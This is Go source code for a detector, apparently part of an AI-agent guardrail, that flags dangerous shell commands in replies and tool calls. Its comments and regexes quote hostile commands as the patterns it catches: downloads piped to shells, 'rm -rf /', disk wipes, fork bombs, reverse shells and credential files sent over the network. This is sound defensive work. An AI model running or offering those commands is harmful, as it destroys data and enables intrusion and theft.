package app

import (
	"encoding/json"
	"regexp"
	"sort"
	"strings"

	"github.com/ayege/cigua/core/domain"
)

// DetectorCodeSafety is the built-in rule for commands that run downloaded
// code or destroy data.
const DetectorCodeSafety = "cigua-code-safety"

// IDAgentCodeExec is CG-AG-006: unexpected code execution by an agent.
const IDAgentCodeExec domain.DetectionID = "CG-AG-006"

// IDMaliciousCode is CG-CODE-001: malicious code or command injection.
const IDMaliciousCode domain.DetectionID = "CG-CODE-001"

const (
	codeSafetyScore = 0.9
	// installerScore: `curl https://named.host/install.sh | sh` in a reply.
	// It is the documented install idiom of many tools (rustup, uv, nvm,
	// Homebrew), so a reply that shows it is reported, not blocked. A tool
	// call that runs it, or a plaintext or bare-IP source, fires.
	installerScore = 0.45
	// toolResultScore caps every score in a tool result. What a tool
	// returned is text the agent reads, not a command it runs: a README, a
	// scanner report or a page that quotes `curl URL | sh` is common, and a
	// block on a tool result has no approval path. Below the default
	// threshold (0.5) the detection is recorded with the inspection and a
	// profile that lowers the threshold flags it; the call that would run
	// the command is judged as a tool call (CG-AG-006, 0.9).
	toolResultScore = 0.45
	maxCodeSpans    = 32
)

// DetectCodeSafety reports shell commands that run code fetched from the
// network or destroy data, which the CRS rules miss at paranoia level 1:
//
//   - piping a download into a shell or interpreter (`curl … | sh`,
//     `bash <(curl …)`, `sh -c "$(wget …)"`, PowerShell `iex (iwr …)`,
//     `powershell -enc <base64>`);
//   - recursive deletion of the file-system root, a home directory or a
//     system directory (`rm -rf /`, `rm -rf ~`, `--no-preserve-root`);
//   - writing to raw disks (`mkfs … /dev/…`, `dd of=/dev/sda`, `> /dev/sda`,
//     `wipefs`, `shred`);
//   - fork bombs;
//   - reverse shells (`/dev/tcp/host/port`, `nc -e`, `mkfifo … nc`,
//     `socat … exec:`, socket code that spawns a shell);
//   - `chmod 777 /` and setuid shells;
//   - a credential file and a network tool in one command
//     (`curl -d @~/.aws/credentials …`, `cat ~/.ssh/id_rsa | nc …`).
//
// Rule for prose versus code: the patterns match command syntax, not words,
// so they fire wherever the syntax appears (prose, inline code, fenced
// block), in replies and in tool calls alike. A security tutorial that quotes
// a working reverse shell is blocked in a reply; set CG-CODE-001 to flag in
// its profile if that is expected. The exceptions are the installer idiom
// above (an https download from a named host piped to a shell) and prose
// that names the pattern with no source (`curl | sh`): reported in a reply,
// fired in a tool call.
//
// A tool call is also read for the command classes of codesafety_toolcall.go
// (environment or credential directory sent over the network, decoded payload
// run by a shell, account and privilege changes, a credential file printed,
// security tools and the firewall switched off, miners), which a reply is not.
//
// A tool call (direction TOOL_CALL) is reported as CG-AG-006, anything else
// as CG-CODE-001 (in a tool result at most toolResultScore). JSON tool-call arguments are decoded first and string
// arrays joined (["rm","-rf","/"]), so JSON escaping hides nothing; their
// detections carry no spans. Every check is linear in the input: substring
// prefilters, then RE2 expressions on the lines that pass them.
func DetectCodeSafety(text string, dir domain.Direction) []domain.Detection {
	id := IDMaliciousCode
	if dir == domain.DirectionToolCall {
		id = IDAgentCodeExec
	}
	cs := &codeScan{toolCall: dir == domain.DirectionToolCall, toolResult: dir == domain.DirectionToolResult}
	if doc, ok := jsonDocument(text); ok {
		cs.noSpans = true
		cs.walk(doc, 1)
		return cs.result(id)
	}
	cs.scan(text, 0)
	// JSON escaped in other text is read as it decodes too, with
	// the spans of what was written.
	readings := jsonReadings(text)
	seen := make(map[codeHit]bool, len(cs.hits))
	for _, h := range cs.hits {
		seen[h] = true
	}
	for _, r := range readings {
		rs := &codeScan{toolCall: cs.toolCall, toolResult: cs.toolResult}
		rs.scan(r.text, 0)
		for _, h := range rs.hits {
			h.span = domain.Span{Start: r.source(h.span.Start), End: r.source(h.span.End)}
			if !seen[h] {
				seen[h] = true
				cs.hits = append(cs.hits, h)
			}
		}
	}
	return cs.result(id)
}

// jsonDocument decodes text when it is a JSON object or array.
func jsonDocument(text string) (any, bool) {
	t := strings.TrimLeft(text, " \t\r\n")
	if t == "" || t[0] != '{' && t[0] != '[' {
		return nil, false
	}
	var doc any
	if json.Unmarshal([]byte(t), &doc) != nil {
		return nil, false
	}
	return doc, true
}

type codeHit struct {
	kind  string
	score float64
	span  domain.Span
}

type codeScan struct {
	toolCall   bool
	toolResult bool // scores are capped at toolResultScore
	noSpans    bool
	hits       []codeHit
	// image is set while the content of a file a tool call writes under a
	// Dockerfile's name is read (walk): the accounts its RUN lines make are
	// the image's, not this host's, so the account rules do not fire.
	image bool
	// fn is the function the call defined last, funcs those whose body runs
	// their arguments (toolCallLine).
	fn    string
	funcs map[string]bool
	// cwd is the directory the call's commands run in, as far as it is
	// known ("" when not), files the files they wrote, by path, with what
	// they hold (codesafety_shellread.go): both span the lines and strings
	// of one call.
	cwd   string
	files map[string]string
	// vars are the variables the call set to a literal word (assign).
	vars map[string]string
	// src maps the offsets of a text with its continuations joined back to
	// the text scanned, which starts at srcOff (scan); nil when it had none.
	src    *jsonReading
	srcOff int
}

func (cs *codeScan) add(kind string, score float64, start, end int) {
	if cs.src != nil {
		start, end = cs.srcOff+cs.src.source(start), cs.srcOff+cs.src.source(end)
	}
	if cs.toolCall {
		score = codeSafetyScore
	}
	if cs.toolResult {
		score = min(score, toolResultScore)
	}
	cs.hits = append(cs.hits, codeHit{kind: kind, score: score, span: domain.Span{Start: start, End: end}})
}

func (cs *codeScan) result(id domain.DetectionID) []domain.Detection {
	if len(cs.hits) == 0 {
		return nil
	}
	d := domain.Detection{ID: id, Detector: DetectorCodeSafety}
	kinds := map[string]bool{}
	for _, h := range cs.hits {
		d.Score = max(d.Score, h.score)
		kinds[h.kind] = true
		if !cs.noSpans && len(d.Spans) < maxCodeSpans {
			d.Spans = append(d.Spans, h.span)
		}
	}
	names := make([]string, 0, len(kinds))
	for k := range kinds {
		names = append(names, k)
	}
	sort.Strings(names)
	d.Message = "dangerous command: " + strings.Join(names, ", ")
	return []domain.Detection{d}
}

// walk scans every string of a decoded JSON document; an array of strings is
// also scanned joined with spaces (an argv list). A string that is itself a
// JSON document (the arguments string of a tool call) is walked instead, up
// to maxJSONDepth decodings, as the document itself is; depth is the
// decodings so far. The content a call writes to a Dockerfile is read with
// cs.image set (dockerfileWrite).
func (cs *codeScan) walk(v any, depth int) {
	switch t := v.(type) {
	case string:
		if depth < maxJSONDepth {
			if doc, ok := jsonDocument(t); ok {
				cs.walk(doc, depth+1)
				return
			}
		}
		cs.scan(t, 0)
	case map[string]any:
		image := !cs.image && dockerfileWrite(t)
		for k, e := range t {
			// The working directory a shell tool is given is where its
			// relative paths are (cwd: ~/.ssh, cmd: echo k >> authorized_keys).
			if d, ok := e.(string); ok && cs.toolCall && cwdKeys[normKey(k)] && d != "" {
				if cs.cwd = cs.path(lowerASCII(d)); len(cs.cwd) > maxGlobLen {
					cs.cwd = ""
				}
			}
		}
		for k, e := range t {
			if image && writeContentKeys[normKey(k)] {
				cs.image = true
				cs.walk(e, depth)
				cs.image = false
				continue
			}
			cs.walk(e, depth)
		}
	case []any:
		parts := make([]string, 0, len(t))
		for _, e := range t {
			if s, ok := e.(string); ok {
				parts = append(parts, s)
				if depth < maxJSONDepth {
					if doc, ok := jsonDocument(s); ok {
						cs.walk(doc, depth+1)
					}
				}
			} else {
				cs.walk(e, depth)
			}
		}
		if len(parts) > 0 {
			cs.scan(strings.Join(parts, " "), 0)
		}
	}
}

// writePathKeys name the file a write tool writes; writeContentKeys the text it
// writes there (Write and Edit, MCP write_file and edit_file), lower case and
// without "_".
var (
	writePathKeys    = map[string]bool{pathName: true, "filepath": true, "file": true, "filename": true, "target": true, "dest": true, "destination": true}
	writeContentKeys = map[string]bool{"content": true, "contents": true, "text": true, "newstring": true, "newstr": true, "newtext": true, "filetext": true, "edits": true}
)

func normKey(k string) string { return strings.ReplaceAll(strings.ToLower(k), "_", "") }

// dockerfileWrite reports the arguments of a call that writes a file named
// as a Dockerfile or a Containerfile (Dockerfile, Dockerfile.dev,
// app.dockerfile), by the last element of its path.
func dockerfileWrite(args map[string]any) bool {
	for k, v := range args {
		p, ok := v.(string)
		if !ok || !writePathKeys[normKey(k)] {
			continue
		}
		base := strings.ToLower(p[strings.LastIndexAny(p, `/\`)+1:])
		for _, n := range []string{"dockerfile", "containerfile"} {
			if ext, ok := strings.CutPrefix(base, n+"."); base == n || ok && !strings.Contains(ext, ".") && !scriptExts[ext] || strings.HasSuffix(base, "."+n) {
				return true
			}
		}
	}
	return false
}

// scriptExts are the extensions of a script a shell or interpreter runs: a
// Dockerfile.sh is no Dockerfile.
var scriptExts = map[string]bool{"sh": true, cmdBash: true, "zsh": true, "py": true, "pl": true, "rb": true, "ps1": true, "js": true}

// scan checks text line by line, with its continuations joined (a backslash
// before a newline); off is added to every span, which point at the bytes of
// text.
func (cs *codeScan) scan(text string, off int) {
	if r := continuations(text); r != nil {
		prev, prevOff := cs.src, cs.srcOff
		cs.src, cs.srcOff = r, off
		cs.lines(r.text, 0)
		cs.src, cs.srcOff = prev, prevOff
		return
	}
	cs.lines(text, off)
}

func (cs *codeScan) lines(text string, off int) {
	for len(text) > 0 {
		line := text
		if i := strings.IndexByte(text, '\n'); i >= 0 {
			line, text = text[:i], text[i+1:]
		} else {
			text = ""
		}
		cs.line(line, off)
		off += len(line) + 1
	}
}

// lowerASCII lower-cases ASCII letters and turns backslashes into slashes,
// keeping every byte offset.
func lowerASCII(s string) string {
	b := []byte(s)
	for i, c := range b {
		switch {
		case c >= 'A' && c <= 'Z':
			b[i] = c + 32
		case c == '\\':
			b[i] = '/'
		}
	}
	return string(b)
}

var (
	reURL       = regexp.MustCompile(`(?:https?|ftp)://[^\s'"|)<>` + "`" + `]+`)
	rePSExec    = regexp.MustCompile(`\b(?:iex|invoke-expression)\b`)
	rePSFetch   = regexp.MustCompile(`\b(?:iwr|irm|invoke-webrequest|invoke-restmethod|downloadstring|downloadfile|net\.webclient|start-bitstransfer)\b`)
	rePSEncoded = regexp.MustCompile(`\b(?:powershell|pwsh)(?:\.exe)?\b[^\n]*\s-e(?:nc|ncodedcommand)?\s+[a-z0-9+/=]{16,}`)
	reMkfs      = regexp.MustCompile(`\bmkfs(?:\.[a-z0-9]+)?\b[^\n]*/dev/`)
	reDD        = regexp.MustCompile(`\bdd\b[^\n]*\bof=/dev/(?:sd|hd|nvme|xvd|vd|disk|rdisk|mmcblk)`)
	reDiskWrite = regexp.MustCompile(`>\s*/dev/(?:sd|hd|nvme|xvd|vd|disk|rdisk|mmcblk)[a-z0-9]*`)
	reWipe      = regexp.MustCompile(`\b(?:wipefs|shred)\b[^\n]*/dev/`)
	reForkBomb  = regexp.MustCompile(`([a-z_:.][a-z0-9_:.]*)\s*\(\)\s*\{\s*([a-z_:.][a-z0-9_:.]*)\s*\|\s*([a-z_:.][a-z0-9_:.]*)\s*&`)
	reDevTCP    = regexp.MustCompile(`/dev/(?:tcp|udp)/[^/\s]+/[0-9]+`)
	reNCExec    = regexp.MustCompile(`\b(?:nc|ncat|netcat)(?:\.[a-z]+)?\b[^\n;&]*(?:\s-[a-z]*e\s|\s-c\s|\s--(?:sh-)?exec\b)`)
	reNetTool   = regexp.MustCompile(`\b(?:nc|ncat|netcat|telnet|curl|wget|scp|rsync|s?ftp|socat|rclone|gsutil|aws\s+s3|iwr|irm|invoke-webrequest|invoke-restmethod)\b|/dev/tcp/`)
	reSocat     = regexp.MustCompile(`\bsocat\b[^\n]*\b(?:exec|system):`)
	reChmod     = regexp.MustCompile(`\bchmod\s+(?:-[a-z]+\s+)*(?:0?777|a\+rwx|ugo\+rwx)\s+["']?(?:/|~|\$home|\$\{home\})["']?(?:\s|$|\*|;|&|\|)|\bchmod\s+(?:-[a-z]+\s+)*(?:[ugoa]*\+s|[0-7]?[4-7][0-7]{3})\s+\S*/(?:ba|z|da)?sh\b`)
)

// credentialPaths are files whose contents are credentials.
var credentialPaths = []string{".aws/credentials", sshKeyPrefix, ".netrc", ".git-credentials", "/etc/shadow", "/etc/gshadow", ".kube/config",
	".docker/config.json", ".npmrc", ".pypirc", "application_default_credentials", ".config/gh/hosts.yml"}

func (cs *codeScan) line(raw string, off int) {
	l := lowerASCII(raw)
	at := func(kind string, score float64, loc []int) {
		if loc != nil {
			cs.add(kind, score, off+loc[0], off+loc[1])
		}
	}
	// plain is the line without the quotes and escapes a word can hide a
	// command name behind (c\url, "cu"rl), for the prefilters; a $'...' word
	// can hide any name (hidden), so its line passes them all.
	plain, hidden := l, strings.Contains(raw, "$'")
	if strings.ContainsAny(raw, `\'"`) {
		plain = lowerASCII(quoteStripper.Replace(raw))
	}
	has := func(name string) bool { return hidden || strings.Contains(plain, name) }
	if has("curl") || has("wget") || has("fetch") {
		for _, loc := range fetchToShell(raw, l) {
			cs.add("download piped to a shell", pipeScore(raw, loc), off+loc[0], off+loc[1])
		}
	}
	if cs.toolCall {
		for _, loc := range decodeToShell(raw, l, has) {
			cs.add("decoded payload run by a shell", codeSafetyScore, off+loc[0], off+loc[1])
		}
		cs.toolCallLine(raw, l, off)
	}
	if strings.Contains(l, "iex") || strings.Contains(l, "invoke-expression") {
		if loc := rePSExec.FindStringIndex(l); loc != nil && rePSFetch.MatchString(l) {
			at("PowerShell download executed", codeSafetyScore, loc)
		}
	}
	if strings.Contains(l, " -e") && (strings.Contains(l, "powershell") || strings.Contains(l, "pwsh")) {
		at("encoded PowerShell command", codeSafetyScore, rePSEncoded.FindStringIndex(l))
	}
	if has("rm") {
		cs.rm(raw, l, off)
	}
	if strings.Contains(l, "/dev/") {
		// Each expression runs only when its own literal is present.
		for _, c := range []struct {
			lit string
			re  *regexp.Regexp
		}{{"mkfs", reMkfs}, {"of=/dev/", reDD}, {">", reDiskWrite}, {"wipefs", reWipe}, {"shred", reWipe}} {
			if strings.Contains(l, c.lit) {
				if loc := c.re.FindStringIndex(l); loc != nil {
					at("raw disk overwritten", codeSafetyScore, loc)
					break
				}
			}
		}
	}
	if strings.Contains(l, "()") && strings.Contains(l, "&") {
		for _, m := range reForkBomb.FindAllStringSubmatchIndex(l, maxCodeSpans) {
			a, b, c := l[m[2]:m[3]], l[m[4]:m[5]], l[m[6]:m[7]]
			if a == b && b == c {
				at("fork bomb", codeSafetyScore, m[:2])
			}
		}
	}
	if strings.Contains(l, "%0|%0") {
		at("fork bomb", codeSafetyScore, []int{strings.Index(l, "%0|%0"), strings.Index(l, "%0|%0") + 5})
	}
	cs.reverseShell(l, off)
	if strings.Contains(l, "chmod") {
		at("world-writable root or setuid shell", codeSafetyScore, reChmod.FindStringIndex(l))
	}
	cs.credentialExfil(l, off)
}

// scriptRunners are the interpreters, besides the POSIX shells
// (posixShells), that a download is piped into.
var scriptRunners = map[string]bool{cmdPerl: true, "ruby": true, "node": true, "php": true, "iex": true, "source": true, "eval": true, ".": true}

func isShellWord(w string) bool {
	w = strings.TrimPrefix(strings.TrimPrefix(w, "/usr"), "/bin/")
	if posixShells[w] || scriptRunners[w] {
		return true
	}
	if rest, ok := strings.CutPrefix(w, "python"); ok {
		return strings.Trim(rest, "0123456789.") == ""
	}
	return false
}

// proseQuotes are the quotes and brackets prose puts around a command,
// typographic quotes included (“curl … | sh”, ‘… | bash’, [curl … | sh]).
const proseQuotes = `"'“”‘’«»[]`

// proseTrim strips what prose puts around a word: the quotes of a quoted
// command and the punctuation that ends a clause, so `"… | bash"`, `… | sh.`
// and `… | sh,` name the shell. A redirection written against the
// word ends it (`… | sh>/dev/null`). A word that is only punctuation (the
// dot command) is kept as it is.
func proseTrim(w string) string {
	if i := strings.IndexAny(w, "<>"); i > 0 {
		w = w[:i]
	}
	t := strings.TrimLeft(w, proseQuotes)
	if r := strings.TrimRight(t, proseQuotes+`.,;:!?…`); r != "" {
		return r
	}
	return strings.TrimRight(t, proseQuotes)
}

func isFetchWord(w string) bool { return w == cmdCurl || w == cmdWget || w == "fetch" }

// pipeFilters pass a download on unchanged or decoded, so a shell after them
// still runs it (`curl … | base64 -d | sh`, `curl … | tee log | sh`).
var pipeFilters = map[string]bool{"tee": true, "cat": true, cmdBase64: true, "gunzip": true, "zcat": true,
	"xxd": true, cmdOpenssl: true, "tr": true, "rev": true, "sed": true, "grep": true, "head": true, "tail": true}

// isPipeShell is isShellWord for the word after a pipe, which may also name
// the user's shell through $SHELL.
func isPipeShell(w string) bool {
	return w == "$shell" || w == "${shell}" || isShellWord(w)
}

// quoteStripper drops the quotes and escapes of a line for the prefilters.
var quoteStripper = strings.NewReplacer(`\`, "", `'`, "", `"`, "")

// fetchToShell finds a download piped into a shell (`curl … | sh`) or
// substituted into one (`bash <(curl …)`, `sh -c "$(wget …)"`). It walks the
// line once by tokens, so it is linear in the line. raw is the line, l the
// line lower-cased (lowerASCII).
func fetchToShell(raw, l string) [][]int {
	return payloadToShell(raw, l, func(words []string, i int) bool { return isFetchWord(words[i]) })
}

// decodeToShell finds a decoded payload piped or substituted into a shell
// (`base64 -d f | sh`, `sh <(xxd -r -p f)`), whatever the payload's source.
// has is the prefilter of the line (line).
func decodeToShell(raw, l string, has func(string) bool) [][]int {
	if !has(cmdBase64) && !has("xxd") && !has(cmdOpenssl) {
		return nil
	}
	return payloadToShell(raw, l, func(words []string, i int) bool {
		return decodes(words[i], words[i+1:min(len(words), i+1+decodeWindow)])
	})
}

// decodes reports a command name and the words after it that decode: base64
// -d, xxd -r or openssl enc -d, with the flag among the words up to the
// first operator.
func decodes(name string, args []string) bool {
	var flags string // the letters that make the command decode
	switch name {
	case cmdBase64:
		flags = "dD"
	case "xxd":
		flags = "r"
	case cmdOpenssl:
		flags = "d"
	default:
		return false
	}
	for _, a := range args {
		if a == "|" || a == ";" || a == "&" {
			return false
		}
		if a == "--decode" || a == "-decode" || strings.HasPrefix(a, "-") && !strings.HasPrefix(a, "--") && strings.ContainsAny(a[1:], flags) && (name != cmdOpenssl || a == "-d") {
			return true
		}
	}
	return false
}

// decodeWindow is how many words after a decoder's name are read for its flag.
const decodeWindow = 6

// Command names the tool-call rules and the pipeline reader share.
const (
	cmdCurl    = "curl"
	cmdBase64  = "base64"
	cmdOpenssl = "openssl"
	cmdSudo    = "sudo"
	cmdWget    = "wget"
	cmdSocat   = "socat"
	cmdTimeout = "timeout"
	cmdBash    = "bash"
	cmdPerl    = "perl"
	cmdXargs   = "xargs"
	cmdSkill   = "skill"
	cmdEcho    = "echo"
	cmdPrintf  = "printf"
	cmdGpasswd = "gpasswd"
	// sshKeyPrefix starts the name of a private key in ~/.ssh.
	sshKeyPrefix = ".ssh/id_"
)

// payloadToShell finds a payload (isSource reports the word that starts it,
// words[i] its command name) piped or substituted into a shell. Each word is
// read as the shell reads it (unquote: c\url, "curl", s\h).
func payloadToShell(raw, l string, isSource func(words []string, i int) bool) [][]int {
	toks := wordSpans(l, shellBreaks)
	words := make([]string, len(toks))
	names := make([]string, len(toks)) // the command name of each word, without a path
	for k, t := range toks {
		words[k] = unquote(raw[t[0]:t[1]])
		w := strings.Trim(words[k], "/")
		names[k] = w[strings.LastIndexByte(w, '/')+1:]
	}
	word := func(k int) string { return words[k] }
	var out [][]int
	fetchAt := -1 // byte offset of the payload's command in the current pipeline stage
	opened := -1  // the first word of the open $(...) or <(...), whose pipeline a shell runs
	prevEnd := 0
	for i := 0; i < len(toks) && len(out) < maxCodeSpans; i++ {
		if gap := l[prevEnd:toks[i][0]]; strings.IndexByte(gap, ')') >= 0 {
			opened = -1
		} else if strings.HasSuffix(strings.TrimRight(gap, " \t"), "(") {
			opened = i
		}
		prevEnd = toks[i][1]
		w := strings.Trim(words[i], `/`)
		switch {
		case w == ";" || w == "&" && !redirectAmp(l, toks[i]):
			fetchAt, opened = -1, -1
		case w == "|":
			if fetchAt < 0 {
				continue
			}
			// The next stage, after sudo [flags], env VAR=value and the
			// prefixes that run the command they are given, and the
			// command xargs runs with the payload as its words.
			j := runCommand(word, i+1, len(toks))
			if j < len(toks) && CommandName(words[j]) == cmdXargs {
				j = xargsCommand(word, j+1, len(toks))
			}
			if j < len(toks) {
				switch next := proseTrim(words[j]); {
				case isPipeShell(next) || isPipeShell(CommandName(next)):
					out = append(out, []int{fetchAt, toks[j][1]})
				case pipeFilters[CommandName(next)]:
					continue // the payload goes on to the next stage
				}
			}
			fetchAt = -1
		case isSource(names, i):
			if fetchAt < 0 {
				fetchAt = toks[i][0]
			}
			// Substitution: the previous tokens are `<shell> [-c] ["]$(` or
			// `<shell> <(`, before the payload or before the pipeline it is
			// in (eval "$(echo … | base64 -d)").
			subst := substitutedInto(l, toks, i)
			if subst < 0 && opened >= 0 && opened < i {
				subst = substitutedInto(l, toks, opened)
			}
			if subst >= 0 {
				out = append(out, []int{subst, toks[i][1]})
			}
		}
	}
	return out
}

// runCommand returns the index of the command word that the stage of words
// j to end-1 runs (word(k) is word k as the shell reads it): past sudo and
// doas with their flags and the values of those, env, nice and timeout with
// theirs, the other prefixes that run the command they are given, the
// reserved words a shell reads before a command (if, then, do, !, {), flags
// and VAR=value words, and redirections. A prefix written with its path
// (/usr/bin/sudo) is the prefix. It returns end when the stage runs none.
func runCommand(word func(int) string, j, end int) int {
	prev := ""
	for j < end {
		raw := word(j)
		n := CommandName(raw)
		switch {
		case raw == "&": // of a redirection (&>file): an operator would have ended the stage
		case (prev == cmdSudo || prev == "doas") && (sudoValueFlags[raw] || len(raw) == 2 && sudoValueFlags[strings.ToUpper(raw)]),
			prev == "env" && (raw == "-u" || raw == "-c"), prev == "nice" && raw == "-n",
			prev == cmdTimeout && (raw == "-s" || raw == "-k" || raw == "--signal" || raw == "--kill-after"),
			prev == "stdbuf" && (raw == "-i" || raw == "-o" || raw == "-e"):
			j += 2
			continue
		case redirWords(word, j, end) > 0:
			// A redirection before the command (< file cat, 2>/dev/null cmd).
			j += redirWords(word, j, end)
			continue
		case prev == cmdTimeout && !strings.HasPrefix(raw, "-"):
			prev = "" // its duration
		case n == cmdSudo || n == "doas" || n == "env" || n == "nice" || n == cmdTimeout || n == "stdbuf":
			prev = n
		case n == "exec" || n == "command" || n == "nohup" || n == prefixTime || n == "setsid" || n == "builtin" || n == "coproc" || shellPrefixes[raw],
			// busybox and toybox run the applet they are given; unbuffer
			// and fakeroot the command.
			n == "busybox" || n == "toybox" || n == "unbuffer" || n == "fakeroot":
		case strings.HasPrefix(raw, "-") || strings.Contains(raw, "="):
		default:
			return j
		}
		j++
	}
	return end
}

// substitutedInto returns the start of the shell command that runs the
// output of the fetch at token i through $(…) or <(…), or -1.
func substitutedInto(l string, toks [][2]int, i int) int {
	start := toks[i][0]
	k := start - 1
	for k >= 0 && (l[k] == ' ' || l[k] == '\t') {
		k--
	}
	if k < 1 || l[k] != '(' || (l[k-1] != '$' && l[k-1] != '<') {
		return -1
	}
	// The token holding "$(" or "<(" ends the shell's argument list; walk
	// back over an optional quote and -c to the shell word.
	for j := i - 1; j >= 0 && j >= i-4; j-- {
		w := strings.Trim(l[toks[j][0]:toks[j][1]], `"'/$<(`)
		if w == "" || w == "-c" {
			continue
		}
		if isShellWord(w) {
			return toks[j][0]
		}
		return -1
	}
	return -1
}

// pipeScore scores a download piped to a shell in a reply: an https URL to
// a named host is the installer idiom (reported); plaintext, a bare IP or no
// visible URL fires. A download with no source at all, only flags or a
// placeholder (`curl | sh`, `curl … | sh`, `wget -O- URL | bash`), is prose
// naming the pattern and downloads nothing, so it is reported too; a source
// the reply hides (`curl "$u" | sh`, `curl evil.example/x | sh`) still fires.
func pipeScore(raw string, loc []int) float64 {
	span := raw[loc[0]:loc[1]]
	u := reURL.FindString(span)
	if u == "" {
		if namesThePattern(lowerASCII(span)) {
			return installerScore
		}
		return codeSafetyScore
	}
	if _, insecure, _ := sourceTrust(u); insecure || !strings.HasPrefix(strings.ToLower(u), "https://") {
		return codeSafetyScore
	}
	return installerScore
}

// pipePlaceholders stand for a URL in prose.
var pipePlaceholders = map[string]bool{"…": true, "...": true, "url": true, "<url>": true}

// namesThePattern reports a pipeline span (lower-cased) whose download stage
// has no source: after the fetch word, up to the first pipe, only flags and
// placeholders.
func namesThePattern(span string) bool {
	toks := wordSpans(span, shellBreaks)
	for _, t := range toks[min(1, len(toks)):] {
		w := span[t[0]:t[1]]
		if w == "|" {
			return true
		}
		if strings.HasPrefix(w, "-") {
			continue
		}
		if p := strings.Trim(w, proseQuotes+"/"); p != "" && !pipePlaceholders[p] {
			return false
		}
	}
	return false
}

func (cs *codeScan) reverseShell(l string, off int) {
	if strings.Contains(l, "/dev/tcp/") || strings.Contains(l, "/dev/udp/") {
		if loc := reDevTCP.FindStringIndex(l); loc != nil {
			cs.add("reverse shell", codeSafetyScore, off+loc[0], off+loc[1])
		}
	}
	if strings.Contains(l, "nc") || strings.Contains(l, "netcat") {
		if loc := reNCExec.FindStringIndex(l); loc != nil {
			cs.add("reverse shell", codeSafetyScore, off+loc[0], off+loc[1])
		}
		if i := strings.Index(l, "mkfifo"); i >= 0 && reNetTool.MatchString(l) {
			cs.add("reverse shell", codeSafetyScore, off+i, off+len(l))
		}
	}
	if strings.Contains(l, "socat") {
		if loc := reSocat.FindStringIndex(l); loc != nil {
			cs.add("reverse shell", codeSafetyScore, off+loc[0], off+loc[1])
		}
	}
	sock := strings.Index(l, "socket")
	if sock < 0 {
		sock = strings.Index(l, "fsockopen")
	}
	if sock >= 0 {
		for _, sh := range []string{"dup2", "pty.spawn", "/bin/sh", "/bin/bash", "cmd.exe", "powershell"} {
			if strings.Contains(l, sh) {
				cs.add("reverse shell", codeSafetyScore, off+sock, off+len(l))
				return
			}
		}
	}
}

func (cs *codeScan) credentialExfil(l string, off int) {
	for _, p := range credentialPaths {
		i := strings.Index(l, p)
		if i < 0 {
			continue
		}
		if p == sshKeyPrefix {
			// Public keys are meant to be shared.
			end := i + len(p)
			for end < len(l) && l[end] != ' ' && l[end] != '\t' && l[end] != '"' && l[end] != '\'' {
				end++
			}
			if strings.HasSuffix(l[i:end], ".pub") {
				continue
			}
		}
		if loc := reNetTool.FindStringIndex(l); loc != nil {
			cs.add("credential file sent over the network", codeSafetyScore, off+min(i, loc[0]), off+len(l))
			return
		}
	}
}

// Recursive deletion targets that destroy a system or a user's data.
var rmTargets = map[string]bool{"/": true, "/*": true, "~": true, "$home": true, "${home}": true, "/home": true, "/root": true,
	"/etc": true, "/usr": true, "/var": true, "/boot": true, "/bin": true, "/sbin": true, "/lib": true, "/opt": true,
	"/srv": true, "/system": true, "/users": true, "c:": true, "c:/windows": true, "c:/users": true}

// rm finds `rm` commands with a recursive flag and a destructive target.
func (cs *codeScan) rm(raw, l string, off int) {
	toks := wordSpans(l, shellBreaks)
	word := func(k int) string { return unquote(raw[toks[k][0]:toks[k][1]]) } // \rm, r\m and "rm" are rm
	for i := 0; i < len(toks); i++ {
		w := word(i)
		if w != "rm" && !strings.HasSuffix(w, "/rm") {
			continue
		}
		recursive, bad := false, false
		end := toks[i][1]
		j := i + 1
		for ; j < len(toks); j++ {
			a := word(j)
			// A command ends at a separator; a second "rm" starts a new one.
			// Each token is visited once, so the scan stays linear.
			if a == ";" || a == "&" || a == "|" || a == "rm" {
				break
			}
			end = toks[j][1]
			switch {
			case a == "--no-preserve-root":
				bad = true
			case a == "--recursive" || a == "-r" || a == "-R":
				recursive = true
			case strings.HasPrefix(a, "-") && !strings.HasPrefix(a, "--"):
				if strings.ContainsAny(a, "rR") {
					recursive = true
				}
			default:
				t := strings.Trim(a, `"'`)
				t = strings.TrimSuffix(t, "/*")
				if len(t) > 1 {
					t = strings.TrimRight(t, "/")
				}
				if t == "" {
					t = "/"
				}
				if rmTargets[t] || t == "~/" || strings.HasPrefix(t, "~/*") {
					bad = true
				}
			}
		}
		if recursive && bad {
			cs.add("recursive deletion of a system or home directory", codeSafetyScore, off+toks[i][0], off+end)
		}
		i = j - 1
	}
}

// wordBreaks marks the bytes that end a word in wordSpans: a wordEnd byte is
// dropped, and a wordOwn byte is a word of its own.
type wordBreaks [256]uint8

const (
	wordEnd = 1 + iota
	wordOwn
)

// newWordBreaks returns the breaks for the bytes in end and in own.
func newWordBreaks(end, own string) *wordBreaks {
	b := new(wordBreaks)
	for i := range len(end) {
		b[end[i]] = wordEnd
	}
	for i := range len(own) {
		b[own[i]] = wordOwn
	}
	return b
}

var (
	// spaceBreaks split free text at spaces and tabs (the package guard's
	// install arguments).
	spaceBreaks = newWordBreaks(" \t", "")
	// shellBreaks also split a command line at its operators: ";", "&" and
	// "|" are words of their own (they end a command), and "(", ")" and "`"
	// are dropped.
	shellBreaks = newWordBreaks(" \t()`", ";&|")
)

// wordSpans splits free text into words at breaks, and returns their byte
// spans, so a finding can point at the bytes it read (one tokenizer
// for code safety and the package guard).
func wordSpans(s string, breaks *wordBreaks) [][2]int {
	var out [][2]int
	start := -1
	for i := 0; i < len(s); i++ {
		k := breaks[s[i]]
		if k == 0 {
			if start < 0 {
				start = i
			}
			continue
		}
		if start >= 0 {
			out = append(out, [2]int{start, i})
			start = -1
		}
		if k == wordOwn {
			out = append(out, [2]int{i, i + 1})
		}
	}
	if start >= 0 {
		out = append(out, [2]int{start, len(s)})
	}
	return out
}
